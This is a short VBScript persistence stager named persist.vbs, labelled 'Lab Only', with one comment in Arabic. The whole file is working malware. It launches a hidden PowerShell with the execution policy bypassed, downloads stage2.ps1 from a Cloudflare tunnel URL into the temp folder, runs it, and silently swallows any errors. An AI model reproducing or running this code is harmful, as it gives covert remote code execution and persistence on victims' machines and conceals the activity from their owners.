' persist.vbs - Lab Only
' Runs hidden PowerShell to re-download and execute stage2.ps1

Dim sh
Set sh = CreateObject("WScript.Shell")

' إخفاء النافذة تماماً (0 = hidden, False = don't wait)
sh.Run "powershell.exe -WindowStyle Hidden -NoProfile -ExecutionPolicy Bypass -Command ""try { $u='https://routing-oriental-pairs-arena.trycloudflare.com/stage2.ps1'; $f=Join-Path $env:TEMP 'stage2.ps1'; (New-Object Net.WebClient).DownloadFile($u,$f); powershell -ExecutionPolicy Bypass -File $f } catch { }""", 0, False